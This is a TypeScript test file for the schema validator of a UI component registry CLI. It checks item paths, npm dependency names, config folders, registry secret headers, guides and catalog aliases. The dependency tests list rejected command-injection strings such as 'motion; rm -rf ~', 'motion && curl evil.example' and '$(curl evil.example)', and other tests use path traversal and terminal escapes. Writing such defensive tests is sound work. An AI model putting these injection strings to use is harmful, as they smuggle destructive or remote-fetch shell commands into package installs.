import assert from 'node:assert/strict';
import { mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, describe, test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { buildRegistry } from '../src/build.ts';
import {
  ITEM_TYPES,
  parseCatalog,
  parseConfig,
  parseItem,
  parseManifest,
  registryProblems,
  SchemaError,
  safeDir,
  safePath,
} from '../src/schema.ts';

const here = (path: string): string => fileURLToPath(new URL(path, import.meta.url));
const json = (path: string): Record<string, unknown> => JSON.parse(readFileSync(here(path), 'utf8'));

const refused = (path: string): void => {
  assert.throws(() => safePath(path, 'file'), SchemaError, JSON.stringify(path));
};

describe('item paths', () => {
  test('take lowercase segments and the extensions Crumza ships', () => {
    for (const path of [
      'components/button.css',
      'components/button.tsx',
      'lib/motion/glide.ts',
      'icons/arrow-up.svg',
    ]) {
      assert.equal(safePath(path, 'file'), path);
    }
  });

  test('refuse case variants, control characters and anything outside the allowed characters', () => {
    for (const path of [
      'THEME.css',
      'components/BUTTON.css',
      'components/x\u001b[31mred.css',
      'components/a\nb.css',
      'components/a\u0000b.css',
      'components/a:b.css',
      'components/a b.css',
      'components\\button.css',
      '/etc/button.css',
      'c:/button.css',
      '../button.css',
      'components/../button.css',
      'components/.hidden.css',
      'components//button.css',
    ]) {
      refused(path);
    }
    // The refusal shows the path escaped, so a path cannot paint or clear the terminal it is printed to.
    assert.throws(
      () => safePath('components/x\u001b[2J\u009b31m.css', 'file'),
      (error: Error) => !error.message.includes('\u001b') && !error.message.includes('\u009b'),
    );
  });

  test('refuse a node_modules folder in any case, and any segment that ends in a dot or a space', () => {
    for (const path of [
      'node_modules/left-pad/index.js',
      'components/node_modules/x/index.js',
      'components./w.css',
      'a./b/c.css',
      'components /w.css',
      'components/w.css.',
    ]) {
      refused(path);
    }
    for (const dir of ['node_modules/crumza', 'src/Node_Modules', 'NODE_MODULES', 'src./crumza', 'src /crumza']) {
      assert.throws(() => safeDir(dir, 'dir'), SchemaError, dir);
    }
  });

  test('refuse files agents and tools read: config files, Markdown, JSON', () => {
    for (const path of ['vite.config.js', 'components/next.config.ts', 'agents.md', 'claude.md', 'package.json']) {
      refused(path);
    }
  });

  test('every file of the built-in registry passes', () => {
    const manifest = parseManifest(json('../../ui/registry.json'), 'registry.json');
    assert.ok(manifest.items.length > 100);
  });
});

describe('npm dependencies', () => {
  const item = (dependencies: string[]): unknown => ({ name: 'chart', type: 'component', files: [], dependencies });

  test('take a name or scoped name, with an optional version or tag', () => {
    const fine = ['motion', '@scope/name', 'lodash.debounce', 'react-aria@^3.2.0', '@scope/name@~1.0.0-rc.1', 'x@next'];
    assert.deepEqual(parseItem(item(fine), 'chart').dependencies, fine);
  });

  test('refuse anything a shell would read: spaces, operators, substitutions, control characters', () => {
    for (const dep of [
      'motion; rm -rf ~',
      'motion && curl evil.example',
      'motion | sh',
      '$(curl evil.example)',
      '`id`',
      'motion@>=1 <2',
      'motion@*',
      'motion\nrm',
      'motion\u001b[2J',
      'Motion',
      'git+https://evil.example/x.git',
      'npm:motion@1',
      '../local',
      '',
    ]) {
      assert.throws(() => parseItem(item([dep]), 'chart'), SchemaError, JSON.stringify(dep));
    }
  });
});

describe('crumza.json', () => {
  const config = (dir: string): unknown => ({ framework: 'html', typescript: false, dir });

  test('refuses "." and any folder outside the project', () => {
    for (const dir of ['.', '..', '../escaped', '/abs/crumza', 'src/../../x', 'c:/crumza', 'src/\u001bx', '']) {
      assert.throws(() => parseConfig(config(dir), 'crumza.json'), /crumza\.json\.dir/, dir);
    }
  });

  test('reads a registry that asks for a variable without the prefix, and names the problem without coaching it', () => {
    const keyed = (header: string): unknown => ({
      framework: 'html',
      typescript: false,
      dir: 'crumza',
      registries: { '@acme': { url: 'https://ui.example.com/r/{name}.json', headers: { authorization: header } } },
    });
    // biome-ignore lint/suspicious/noTemplateCurlyInString: the CLI fills ${CRUMZA_ACME_KEY}.
    assert.deepEqual(registryProblems(parseConfig(keyed('Bearer ${CRUMZA_ACME_KEY}'), 'crumza.json')), []);
    // biome-ignore lint/suspicious/noTemplateCurlyInString: a variable the CLI must refuse to send.
    const problems = registryProblems(parseConfig(keyed('Bearer ${ACME_KEY}'), 'crumza.json'));
    assert.deepEqual(problems, [
      {
        registry: '@acme',
        message:
          'crumza.json asks for ACME_KEY, to send to ui.example.com. Crumza sends a registry only variables whose ' +
          'names start with CRUMZA_, so nothing was sent.',
        hint: 'If you did not add ui.example.com yourself, remove it from crumza.json.',
      },
    ]);
  });

  test('refuses the namespaces Crumza keeps for itself, in any case', () => {
    for (const name of ['@crumza', '@crumza-pro', '@Crumza', '@CRUMZA-PRO', '@crumza-pro2', '@crumzax', '@crumza-ui']) {
      const config = {
        framework: 'html',
        typescript: false,
        dir: 'crumza',
        registries: { [name]: 'https://x.example/{name}.json' },
      };
      assert.throws(() => parseConfig(config, 'crumza.json'), SchemaError, name);
    }
  });

  test('takes a folder of its own inside the project, in any case', () => {
    assert.equal(parseConfig(config('src/crumza'), 'crumza.json').dir, 'src/crumza');
    assert.equal(parseConfig(config('src/UI'), 'crumza.json').dir, 'src/UI');
  });
});

describe('guides', () => {
  test('a guide carries docs and no files', () => {
    const guide = parseItem({ name: 'guide-theming', type: 'guide', docs: '# Theming\n' }, 'guide-theming');
    assert.deepEqual(guide.files, []);
    assert.equal(guide.docs, '# Theming\n');
    assert.equal(parseItem({ name: 'guide-react', type: 'guide', docs: '# React', files: [] }, 'g').files.length, 0);
  });

  test('a guide without docs, or with files, is refused', () => {
    assert.throws(() => parseItem({ name: 'guide-x', type: 'guide', files: [] }, 'guide-x'), /docs/);
    assert.throws(
      () =>
        parseItem(
          { name: 'guide-x', type: 'guide', docs: '# X', files: [{ path: 'lib/x.ts', content: '' }] },
          'guide-x',
        ),
      /guide/,
    );
  });

  test('any other item still needs its list of files', () => {
    assert.throws(() => parseItem({ name: 'button', type: 'component' }, 'button'), /files/);
  });
});

describe('build', () => {
  const scratch = mkdtempSync(join(tmpdir(), 'crumza-schema-'));
  after(() => rmSync(scratch, { recursive: true, force: true }));

  test('writes guides as items with docs and no files, and aliases into the catalog', async () => {
    const out = join(scratch, 'out');
    await buildRegistry({
      manifest: here('./fixtures/registry.json'),
      out,
      allowOutside: true,
      guides: [{ name: 'guide-theming', title: 'Theming', docs: '# Theming\n' }],
      aliases: { theming: 'guide-theming', 'push-button': 'button' },
    });
    const read = (path: string): Record<string, unknown> => JSON.parse(readFileSync(join(out, path), 'utf8'));
    const guide = parseItem(read('items/guide-theming.json'), 'guide-theming');
    assert.deepEqual([guide.type, guide.files, guide.docs], ['guide', [], '# Theming\n']);
    const catalog = parseCatalog(read('index.json'), 'index');
    assert.deepEqual(catalog.aliases, { theming: 'guide-theming', 'push-button': 'button' });
    assert.deepEqual(catalog.items.find((item) => item.name === 'guide-theming')?.frameworks, ['react', 'html']);
    await assert.rejects(
      buildRegistry({
        manifest: here('./fixtures/registry.json'),
        out,
        allowOutside: true,
        aliases: { tabs: 'nothing' },
      }),
      /nothing/,
    );
  });
});

describe('catalog aliases', () => {
  const catalog = (aliases: unknown): unknown => ({
    name: 'crumza',
    items: [
      { name: 'field', type: 'component' },
      { name: 'guide-theming', type: 'guide' },
    ],
    aliases,
  });

  test('map other names to items', () => {
    const parsed = parseCatalog(catalog({ 'text-field': 'field', theming: 'guide-theming' }), 'index');
    assert.deepEqual(parsed.aliases, { 'text-field': 'field', theming: 'guide-theming' });
    assert.equal(parseCatalog(catalog(undefined), 'index').aliases, undefined);
  });

  test('refuse an alias to no item, one that hides an item, and one that is not text', () => {
    assert.throws(() => parseCatalog(catalog({ 'text-field': 'nothing' }), 'index'), /nothing/);
    assert.throws(() => parseCatalog(catalog({ field: 'guide-theming' }), 'index'), /field/);
    assert.throws(() => parseCatalog(catalog({ 'text-field': 3 }), 'index'), /expected text/);
    assert.throws(() => parseCatalog(catalog({ 'Text Field': 'field' }), 'index'), /Text Field/);
  });
});

describe('JSON schema files', () => {
  test('list the item types the CLI reads', () => {
    const item = json('../schema/item.json') as { properties: { type: { enum: string[] } } };
    const registry = json('../schema/registry.json') as {
      properties: { items: { items: { properties: { type: { enum: string[] } } } } };
    };
    assert.deepEqual(item.properties.type.enum, [...ITEM_TYPES]);
    assert.deepEqual(registry.properties.items.items.properties.type.enum, [...ITEM_TYPES]);
  });
});
